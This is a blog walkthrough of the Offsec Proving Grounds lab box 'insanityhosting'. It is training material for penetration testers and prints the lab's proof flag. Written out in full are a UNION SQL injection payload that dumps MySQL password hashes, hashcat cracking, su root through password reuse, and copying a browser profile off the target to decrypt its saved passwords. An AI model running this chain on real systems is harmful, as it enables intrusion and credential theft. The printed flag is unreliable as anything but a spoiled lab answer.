---
layout: post
title: "Offsec Proving Grounds - Insanityhosting Walkthrough"
subtitle: "Easy Difficulty"
date: 2026-11-09
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, sqli, union-injection, mysql, firefox-decrypt]
img: ":2026-11-09-insanityhosting/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**insanityhosting** — Linux · Easy Difficulty

Attack surface: sqli, union-injection, mysql, firefox-decrypt, password-reuse, monitoring-app.

**local.txt:** `proof.txt flag: 66dd6b94bcb13fa294521aa485291388`
**proof.txt:** `66dd6b94bcb13fa294521aa485291388`

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| UNION-based SQL injection | Monitoring app (port 80 /monitoring) | MySQL user hash dump → SSH creds |
| Password reuse | root account | elliot123 reused as root password |
| Firefox saved credentials | elliot's browser profile | Webmin root password stored in plaintext |

## Findings

**Attack chain:**

1. Web enum → `/news/` Bludit blog lists author **otis**
2. `/monitoring` login with `otis:123456` (default/weak credentials)
3. UNION SQLi in hostname field → dump `mysql.user` → elliot hash
4. Crack MySQL hash (mode 300) → `elliot:elliot123`
5. SSH as elliot → password reuses to root (`su root`)
6. Firefox profile in `/home/elliot/.mozilla/` → `firefox_decrypt` → Webmin root creds (alternative path)

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd (anonymous login allowed, pub dir empty) |
| 22 | SSH | OpenSSH 7.4 |
| 80 | HTTP | Apache 2.4.6 / CentOS / PHP 7.2.33 |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

## Web Enumeration

```bash
feroxbuster -u http://$ip -C 403 404 -x php,html -t 10 -r -q
```

Directories found:

- `/monitoring` — custom monitoring login panel
- `/webmail` — SquirrelMail 1.4.22
- `/phpmyadmin` — phpMyAdmin (MariaDB 5.5.65)
- `/phpinfo.php` — PHP info page (file_uploads=On, doc root /var/www/html)
- `/news/` — Bludit CMS blog

---

## Enumeration

### Username Discovery

Browsed to `http://192.168.222.124/news/` — Bludit blog with author listed as **otis**. This gave the monitoring app username.

### phpMyAdmin (dead end)

Accessed phpMyAdmin — anonymous MySQL user (USAGE only), no FILE privilege, only `information_schema` visible. INTO OUTFILE blocked. Pivot to web app instead.

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| otis | 123456 | Monitoring app default |
| elliot | elliot123 | MySQL hash crack (hashcat -m 300) |
| root | elliot123 | Password reuse from elliot |
| root | S8Y389KJqWpJuSwFqFZHwfZ3GnegUa | Firefox saved credentials (Webmin) |

---

## Initial Foothold

### UNION SQL Injection — Monitoring App

Logged into `http://192.168.222.124/monitoring` with `otis:123456`.

The hostname input field on the monitoring dashboard is injectable. I used a UNION-based injection to dump MySQL user hashes:

```
" union select 1, user, password, authentication_string from mysql.user; #
```

Output revealed:

```
root | *CDA244FF510B063DA17DFF84FF39BA0849F7920F
elliot | *5A5749F309CAC33B27BA94EE02168FA3C3E7A3E9
```

Cracked elliot's hash with hashcat (MySQL4.1/5+ mode):

```bash
echo "5A5749F309CAC33B27BA94EE02168FA3C3E7A3E9" > elliot.hash
hashcat -m 300 elliot.hash /usr/share/wordlists/rockyou.txt --force
# Result: elliot123
```

SSH'd in as elliot:

```bash
ssh elliot@192.168.222.124
# password: elliot123
```

```bash
find / -name "local.txt" 2>/dev/null
```

---

## Privilege Escalation

### Password Reuse → root

I tried `su root` with elliot's password:

```bash
su root
# password: elliot123
```

It worked — root used the same password as elliot.

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

### Alternative Path — Firefox Profile Decrypt

Elliot's home contains a Firefox profile with saved Webmin credentials:

```bash
# From Kali
scp -r elliot@192.168.222.124:/home/elliot/.mozilla/firefox/esmhp32w.default-default/ .
python3 firefox_decrypt.py .mozilla/firefox/
```

Or use the online tool: <https://keydecryptor.com/decryption-tools/firefox-decrypt>

Upload `key4.db` and `logins.json` from the profile → reveals:

```
URL:      https://localhost:10000
Username: root
Password: S8Y389KJqWpJuSwFqFZHwfZ3GnegUa
```

Port 10000 is Webmin. This is the intended privesc path — password reuse to `su root` was a shortcut.
